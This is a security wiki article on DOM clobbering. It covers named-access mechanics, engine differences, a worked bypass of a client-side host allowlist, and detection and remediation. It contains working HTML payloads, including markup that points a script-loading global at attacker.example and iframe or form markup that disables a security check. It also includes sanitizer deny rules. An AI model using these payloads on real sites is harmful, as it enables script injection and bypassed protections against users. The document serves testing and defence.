# DOM Clobbering

DOM clobbering is a script-less injection technique in which plain HTML markup — no `<script>`, no event handler, no `javascript:` URI — is used to create properties on `window` and `document` that overwrite the variables and object paths a page's own JavaScript depends on, turning "HTML injection only" into working exploitation.

> [!warning] Authorized use only
> Every technique below manipulates a live application's client-side logic. Use it only against systems you own or have explicit written authorization to test — a local lab, a deliberately vulnerable target, a CTF, or a scoped engagement. Clobbering a security check on a production system you do not control is unauthorized access.

---

## Overview

The usual dead end in a client-side assessment reads like this: you have found injection into the page's HTML, but the sanitizer strips `<script>`, strips `on*` attributes, and strips `javascript:` URIs. The scanner reports "HTML injection — low, cosmetic". You can inject a `<div>`, an `<a>`, a `<form>`, an `<img>`. Nothing executes.

DOM clobbering converts that finding into impact. It does not need script execution because it does not inject code — it injects *names*. The HTML standard requires browsers to expose named elements as properties of the global object, so any page that reads a global it did not explicitly define is reading attacker-controlled data the moment your markup lands. It is invisible to CSP (nothing is loaded or evaluated — see [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]]), and it sits alongside [[DOM-Based-Cross-Site-Scripting]] in the source-to-sink model, except the *source* is the DOM tree itself.

Khodayari and Pellegrino systematised the class in *"It's (DOM) Clobbering Time"* (IEEE Symposium on Security and Privacy, 2023), testing 19 browsers; their `TheThing` study of the Tranco top 5K sites reported 9,467 clobberable data flows across 491 affected sites. Those figures are theirs, from that paper — cite them as such, not as a general statistic.

> [!note] Test environment
> Every behaviour asserted below was executed and observed in **Chrome 151** and **Firefox 140** (both headless, Linux, August 2026) against a local HTTP origin. WebKit/Safari was **not** tested — verify separately before relying on this against a Safari target. Engine disagreements are called out explicitly.

---

## The mechanism: named access on `window` and `document`

Two separate specification features do the work, and they have **different** element lists. Getting the lists wrong is the most common reason a clobbering payload silently fails.

### Named access on the Window object

Per the WHATWG HTML Standard (§ *Named access on the Window object*), `window`'s supported property names are:

- the `name` attribute of every `embed`, `form`, `img`, and `object` element;
- the `id` attribute of **every** HTML element;
- the target name of every same-origin document-tree child navigable (a named `<iframe>` / `<frame>`).

So `<div id=foo>` alone is enough to make `window.foo` an element. `<div name=foo>` is not — `div` is not on the `name` list.

### Named access on the Document object

The `Document` interface has a *narrower* list and is declared `[LegacyOverrideBuiltIns]`:

- the `name` attribute of exposed `embed`, `form`, `iframe`, `img`, and `object` elements;
- the `id` attribute of exposed `object` elements;
- the `id` attribute of `img` elements **that also have a non-empty `name`**.

Verified consequence — an `id` on a `div` reaches `window` but not `document`:

```javascript
// Page contains: <div id=simple></div>  and  <img id=imgdoc name=imgdoc>
Object.prototype.toString.call(window.simple);   // "[object HTMLDivElement]"
typeof document.simple;                          // "undefined"
Object.prototype.toString.call(document.imgdoc); // "[object HTMLImageElement]"
```

### What you can and cannot overwrite

`Window` is **not** `[LegacyOverrideBuiltIns]`, and its named-properties object sits below the global object in the prototype chain. Verified in Chrome 151 and Firefox 140:

| Target | Clobberable? | Observed |
| --- | --- | --- |
| An undefined global (`window.appConfig`) | Yes | Returns the element |
| A global created by `var x = …` | No | `var` creates an own property on the global, which shadows the named property |
| A `Window` built-in (`window.origin`, `window.length`) | No | Built-in value returned; the named `<div id=origin>` is ignored |
| `window.location`, `window.top`, `window.document` | No | `[LegacyUnforgeable]` own properties |
| A `Document` built-in such as `document.cookie` | **Yes** | `<img name=cookie>` makes `document.cookie` return `[object HTMLImageElement]` in **both** engines |

That last row is the one people get wrong. `Document` *is* `[LegacyOverrideBuiltIns]`, so document-level named properties genuinely override real API members. Once `<img name=cookie>` is injected, `if (document.cookie.indexOf('sessionid') !== -1)` throws a `TypeError`, and `if (!document.cookie) showCookieBanner()` silently takes the wrong branch. The real accessor is still reachable via `Object.getOwnPropertyDescriptor(Document.prototype, 'cookie').get.call(document)` — which is how you fix code that must read cookies.

---

## Level 1 — clobbering a single global

The simplest and most portable case. A single element with an `id` becomes a `window` property.

Vulnerable page — a comment board whose sanitizer removed `<script>`, `on*` attributes, and `javascript:` URIs, but kept `id`:

```html
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Ticket 4471</title></head>
<body>
  <h1>Ticket 4471</h1>

  <!-- Attacker-controlled comment body is rendered here -->
  <div id="comment-body"><!-- INJECTED MARKUP LANDS HERE --></div>

  <script>
    // Bootstrap: "if the host page didn't override it, use the default CDN"
    var base = window.CDN_BASE || '/static/js/';
    var s = document.createElement('script');
    s.src = base + 'analytics.js';
    document.head.appendChild(s);
  </script>
</body>
</html>
```

There is no DOM XSS sink here in the usual sense: `s.src` is set from a global the page believes only it can set. The injected comment:

```html
<a id="CDN_BASE" href="https://attacker.example/"></a>
```

`HTMLAnchorElement` has a stringifier returning its `href`, resolved to an absolute URL, so the element coerces to a string during concatenation — verified identical in Chrome 151 and Firefox 140:

```javascript
'' + window.CDN_BASE;   // "https://attacker.example/"
s.src;                  // "https://attacker.example/analytics.js"  -> loads and executes

// Resolution applies to relative hrefs too:
// <a id=rel href="//evil.example/x.js">      =>  "http://evil.example/x.js"
// <a id=relpath href="/static/x">            =>  "http://127.0.0.1:8914/static/x"
```

> [!tip] Getting an unresolved string
> `href` is always resolved against the document base URL, so a raw string like `foo` becomes `https://site/foo`. To carry an arbitrary *unresolved* string, use a scheme the URL parser leaves alone — `<a id=X href="cid:anything-you-like">` stringifies to exactly `cid:anything-you-like`.

The other level-1 primitive is **truthiness**: every element is truthy, so injecting `<div id="__SANITIZER_INITIALISED__"></div>` flips a guard like `if (!window.__SANITIZER_INITIALISED__) applyStrictSanitizerConfig();` and the hardening never runs.

---

## Level 2 — nested paths (`window.a.b`)

Real applications rarely read a bare global; they read `config.apiBase` or `settings.template`. You need two levels. There are three ways, and **they do not all work in the same browsers**.

### 2a. The `HTMLCollection` trick — Chromium only

The HTML Standard says that when *more than one* element matches a name, `window.name` must return an `HTMLCollection`. `HTMLCollection` supports named property access over its members' `id` and `name`, which yields a second level:

```html
<a id="config"></a><a id="config" name="apiBase" href="cid:https://attacker.example/"></a>
```

Run against byte-identical markup, the two engines disagree:

| Expression | Chrome 151 | Firefox 140 |
| --- | --- | --- |
| `Object.prototype.toString.call(window.config)` | `[object HTMLCollection]` | `[object HTMLAnchorElement]` |
| `window.config.length` | `2` | `undefined` |
| `String(window.config.apiBase)` | `cid:https://attacker.example/` | `undefined` |

Firefox returns the first matching element rather than a collection, so the duplicate-`id` technique **fails there** (the same divergence appeared with two `<div>` elements sharing an `id`). Treat this payload as Chromium-specific and re-test on the target's actual browser rather than assuming portability.

### 2b. Form clobbering — works in both engines

`HTMLFormElement` is `[LegacyOverrideBuiltIns]` and exposes its listed controls (`input`, `select`, `textarea`, `button`, `object`, `fieldset`, `output`) plus `img` descendants by `id` and `name`. This gives a reliable second level:

```html
<form id="config">
  <input name="apiBase" value="https://attacker.example/">
  <input name="debug" value="true">
</form>
```

Verified in **both** Chrome 151 and Firefox 140:

```javascript
Object.prototype.toString.call(window.config);          // "[object HTMLFormElement]"
Object.prototype.toString.call(window.config.apiBase);  // "[object HTMLInputElement]"
window.config.apiBase.value;                            // "https://attacker.example/"
```

Because the form overrides built-ins, you can also clobber members of the form element itself — `<input name=nodeName>` makes `window.config.nodeName` return an `HTMLInputElement` rather than `"FORM"`, and `<input name=id>` clobbers the form's own `id`. Both confirmed in the two engines.

The catch: `String(window.config.apiBase)` is `"[object HTMLInputElement]"`, **not** the value. Form clobbering gives a truthy object and a `.value` string one level deeper — ideal against `if (config.debug)` or `config.apiBase.value`, useless against `s.src = config.apiBase`.

### 2c. Named iframe with `srcdoc` — works in both engines, with a timing constraint

A same-origin child navigable's name is a `window` property, and its `Window` exposes the ids inside it:

```html
<iframe name="config" srcdoc="<a id=apiBase href='https://attacker.example/'></a>"></iframe>
```

```javascript
Object.prototype.toString.call(window.config);  // "[object Window]"          (both engines)
String(window.config.apiBase);                  // "https://attacker.example/" (both engines)
```

This is the only cross-engine way to get a *string-valued* second level, and nesting it inside the frame gives three levels. The constraint was measured: the iframe document must already be loaded. Reading it from script running synchronously during parsing gives `undefined` in both Chrome 151 and Firefox 140; reading it from the `load` handler works in both. So it lands against bootstrap code running on `DOMContentLoaded`/`load` or later, and fails against inline script that runs immediately after the injection point.

---

## Worked example — defeating a JavaScript security check

This is the case that matters on an engagement: a client-side allowlist enforced in JavaScript, and an injection point that permits only inert markup.

The vulnerable application — a support-ticket viewer with an attachment preview. The server sanitizes the ticket body (no `script`, no `on*`, no `javascript:`) and the front end refuses to open an attachment unless its host is on an allowlist.

```html
<!doctype html>
<html>
<head><meta charset="utf-8"><title>Support — Ticket Viewer</title></head>
<body>
  <h1>Ticket #8812</h1>
  <div id="ticket-body"><!-- SANITIZED, ATTACKER-CONTROLLED TICKET BODY --></div>
  <a href="#" id="preview">Preview attachment</a>
  <script src="/static/js/policy.js"></script>
  <script src="/static/js/preview.js"></script>
</body>
</html>
```

```javascript
// /static/js/policy.js — the "|| {…}" idiom is the bug: it reads a global before defining it.
window.APP_POLICY = window.APP_POLICY || {
  allowedHosts: ['files.support.example', 'cdn.support.example'],
  previewOrigin: 'https://files.support.example'
};

// /static/js/preview.js — runs on load
window.addEventListener('load', function () {
  document.getElementById('preview').addEventListener('click', function (e) {
    e.preventDefault();
    var target = new URL(location.hash.slice(1), window.APP_POLICY.previewOrigin);

    if (window.APP_POLICY.allowedHosts.indexOf(target.host) === -1) {   // the security check
      alert('Blocked: attachment host not allowed');
      return;
    }
    var f = document.createElement('iframe');
    f.src = target.href;
    document.body.appendChild(f);
  });
});
```

Two things are wrong. `policy.js` reads `window.APP_POLICY` before assigning it, so a pre-existing global wins. And the allowlist decision is made entirely in the browser, on data the browser can be made to control.

The injected ticket body — inert markup, nothing a script/event-handler sanitizer would strip:

```html
<iframe name="APP_POLICY"
        srcdoc="<a id=previewOrigin href='https://attacker.example/'></a>
                <form id=allowedHosts><input name=indexOf value=x></form>">
</iframe>
```

What happens when the victim support agent opens the ticket and clicks *Preview attachment*:

1. Named access makes `window.APP_POLICY` the iframe's `Window`, so `window.APP_POLICY || {…}` short-circuits and the real policy object is **never created**.
2. `window.APP_POLICY.previewOrigin` stringifies the anchor to `https://attacker.example/`, so a relative `location.hash` resolves against the attacker's origin.
3. `window.APP_POLICY.allowedHosts` is the injected `<form>`; `.indexOf` is the clobbered `<input>` — an object, not a function. Calling it throws a `TypeError` **before** the `=== -1` comparison, so the `return` in the deny branch is never reached and, in this listener, the whole handler aborts.

Either failure mode is a win, depending on how the guard is written: if the deny branch is inside a `try`/`catch` that swallows errors, control falls through to the load; if the guard is the positive form `if (policy.allowedHosts && policy.allowedHosts.indexOf(h) !== -1) load();`, substitute markup that makes the expression truthy rather than throw.

> [!important] Why this is not "just HTML injection"
> The report is no longer "an attacker can change the page's appearance". It is "an attacker who can post a ticket can make a support agent's browser load and frame attacker-controlled content from the application's own UI, with the client-side host allowlist disabled". That is a different severity conversation, and it is the whole point of learning this technique.

---

## Real-world precedent

**Gmail AMP4Email (2019).** Michał Bentkowski (Securitum) bypassed AMP4Email's markup restrictions using DOM clobbering: `id` attributes were not on the disallowed list, and clobbering AMP's internal `AMP_MODE` state corrupted the URL AMP used to load its own JavaScript. Google fixed it and paid a $5,000 bounty. Note the limitation reported at the time — CSP was not bypassed, so demonstrated impact was constrained. The recurring pattern in the IEEE S&P 2023 dataset is the same shape: libraries reading `window.<LIB>Config` or a `|| {}` default before defining it.

---

## Impact

| Clobbered target | Typical code pattern | Result |
| --- | --- | --- |
| Script/CDN URL global | `s.src = window.CDN_BASE + 'app.js'` | Arbitrary script execution → full XSS, CSP-permitting |
| Client-side allowlist | `policy.allowedHosts.indexOf(h)` | Host/redirect allowlist disabled; chains to [[Unvalidated-Redirects-and-Forwards]] |
| Initialisation guard | `if (!window.__INIT__) hardenPage()` | Security hardening silently skipped |
| Sanitizer config object | `DOMPurify.sanitize(x, window.PURIFY_CFG)` | Sanitizer weakened or disabled → XSS |
| `document.cookie` | `if (document.cookie.includes('consent'))` | `TypeError`, or the wrong branch taken |
| API base path | `fetch(cfg.apiBase + id)` | Requests redirected — see [[Client-Side-Path-Traversal]] |
| Template/partial name | `render(window.tpl)` | See [[Client-Side-Template-Injection]] |

Severity depends entirely on the sink the clobbered value reaches. Rate the outcome, not the clobbering.

---

## Detection

**1. Confirm the injection primitive.** Many sanitizers strip `script`/`on*` but keep `id`. Submit `<a id="clobberCanary" href="cid:CANARY-OK"></a>`, then check the rendered page in DevTools — if `String(window.clobberCanary)` returns `cid:CANARY-OK`, clobbering is live.

**2. Enumerate the globals already backed by DOM elements.** This is the core hunting step — paste into DevTools on the target page:

```javascript
(function () {
  var hits = [];
  document.querySelectorAll('[id], [name]').forEach(function (el) {
    ['id', 'name'].forEach(function (attr) {
      var n = el.getAttribute(attr);
      if (n && window[n] && window[n].nodeType) hits.push(attr + '=' + n);
    });
  });
  console.table(hits);   // names an attacker could already be controlling
})();
```

**3. Grep the JavaScript for the clobberable idioms** — the `||` bootstrap and the bare-global read:

```bash
# ripgrep 15.2.0 — verified present on this host
rg -n --type js 'window\.[A-Za-z_$][\w$]*\s*=\s*window\.[A-Za-z_$][\w$]*\s*\|\|' ./src
rg -n --type js 'if\s*\(\s*!?\s*window\.[A-Za-z_$][\w$]*\s*\)' ./src
rg -n --type js 'document\.(cookie|domain|images|forms|title)\b' ./src
```

**4. Static analysis.** `eslint` v6.4.0 is on this host; its `no-undef` rule with a strict `env`/`globals` config flags every identifier resolved implicitly against the global object — exactly the population you care about. `semgrep` and Burp Suite are **not installed here**; install them rather than assuming those commands exist.

**5. Blue-team signals.** Clobbering generates no unusual network traffic, so detect the *consequences*: CSP `report-uri` violations for `script-src` naming a host you do not ship; client-side error telemetry spiking on `TypeError: x.indexOf is not a function` on a page that renders user HTML (clobbering usually breaks something before it exploits something); and stored user HTML whose `id`/`name` values match identifiers in your own bundles — a cheap, high-signal correlation.

---

## Remediation

Fix the code, not the payload. Filtering `id` is the weakest control here, and it is the one most teams reach for first.

**Never read a global you have not defined**, and **validate the type before use** — a clobbered value is always a DOM node, so a type check is a complete defence at the point of use:

```javascript
// Vulnerable — reads a global before defining it
window.APP_POLICY = window.APP_POLICY || { allowedHosts: [...] };

// Fixed — a module-scoped const is not reachable through named access
const APP_POLICY = Object.freeze({
  allowedHosts: Object.freeze(['files.support.example']),
  previewOrigin: 'https://files.support.example'
});
if (typeof CDN_BASE !== 'string') throw new TypeError('CDN_BASE is not a string');
if (!Array.isArray(APP_POLICY.allowedHosts)) throw new TypeError('policy corrupted');
```

ES modules give you real lexical scope: anything declared `const`/`let` inside a module is not a property of `window` and cannot be clobbered. An IIFE plus `'use strict'` achieves the same for legacy code.

**Reach built-ins through the prototype, not the instance,** in code that must survive a hostile document:

```javascript
const readCookie = Object.getOwnPropertyDescriptor(Document.prototype, 'cookie').get;
const cookies = readCookie.call(document);   // immune to <img name=cookie>
```

**Harden the sanitizer.** If you render user HTML, strip or namespace the attributes that create named properties:

```javascript
const clean = DOMPurify.sanitize(userHtml, {
  FORBID_ATTR: ['id', 'name'],
  FORBID_TAGS: ['form', 'iframe', 'embed', 'object', 'base']
});

// Or prefix them, if you must keep id for accessibility
DOMPurify.addHook('afterSanitizeAttributes', function (node) {
  if (node.hasAttribute('id'))   node.setAttribute('id',   'u_' + node.getAttribute('id'));
  if (node.hasAttribute('name')) node.setAttribute('name', 'u_' + node.getAttribute('name'));
});
```

Forbidding `form`, `iframe`, `embed`, and `object` removes the multi-level primitives even when `id` must stay.

**Do not enforce security decisions in client-side JavaScript.** The allowlist in the worked example is the real defect; clobbering was only the delivery mechanism. Re-make every authorization and destination decision server-side — see [[Access-Control-Vulnerabilities-in-Web-Applications]]. Beyond that: **isolate untrusted markup** in a sandboxed `<iframe sandbox="allow-scripts">` on a separate origin, so a clobbered global cannot touch the parent's; **adopt Trusted Types** — `require-trusted-types-for 'script'` does not stop clobbering but does stop its most valuable outcome, a clobbered string reaching a script sink (see [[Trusted-Types]]); and **prefer `document.getElementById()` over named access** in your own code, which is explicit, unaffected by `name` attributes, and visible in review.

---

## References

- WHATWG HTML Standard — *Named access on the Window object* (`https://html.spec.whatwg.org/multipage/nav-history-apis.html#named-access-on-the-window-object`) — the normative element lists and the `HTMLCollection` rule for multiple matches — and *DOM tree accessors* (`https://html.spec.whatwg.org/multipage/dom.html#dom-tree-accessors`) for the `Document` list and its `[LegacyOverrideBuiltIns]` declaration.
- Soheil Khodayari and Giancarlo Pellegrino, *"It's (DOM) Clobbering Time: Attack Techniques, Prevalence, and Defenses"*, 44th IEEE Symposium on Security and Privacy, 2023 — the systematisation, the 19-browser matrix, and the `TheThing` measurement study. Companion artefacts: `https://domclob.xyz/` and `https://github.com/SoheilKhodayari/DOMClobbering`.
- Michał Bentkowski (Securitum), *"XSS in GMail's AMP4Email via DOM Clobbering"*, 2019 — the canonical real-world case; original URL now redirects, corroborated by SecurityWeek's contemporaneous coverage.
- PortSwigger Web Security Academy — DOM clobbering topic and labs.
- MDN Web Docs — `Window`, `Document`, `HTMLFormElement`, and `HTMLCollection` named property access.

---

## Related
- [[DOM-Based-Cross-Site-Scripting]] — the source-to-sink model this technique feeds; its sink lists are what a clobbered value aims for.
- [[HTML-Injection-Vulnerability]] — the injection primitive DOM clobbering escalates from.
- [[Html-Injection-IFrame]] — iframe injection, which supplies the `srcdoc` primitive used for multi-level clobbering.
- [[Cross-Site-Scripting(XSS)]] — the usual end state once a clobbered value reaches a script sink.
- [[Client-Side-Attacks/Cross-Site-Scripting(XSS)/Content-Security-Policy|Content Security Policy]] — why CSP does not see this attack, and which directives still limit the outcome.
- [[Trusted-Types]] — the control that blocks a clobbered string from reaching a script sink.
- [[Client-Side-Prototype-Pollution]] — the other script-less way to poison an object path the application trusts.
- [[Client-Side-Path-Traversal]] — what happens when the clobbered value is an API base path.
- [[Client-Side-Template-Injection]] — sink class for clobbered template names and expressions.
- [[Same-Origin-Policy]] — why a `srcdoc` iframe is same-origin and therefore usable here.
- [[Source-Code-Review-Methodology]] — how to run the global-read audit across a front-end codebase.
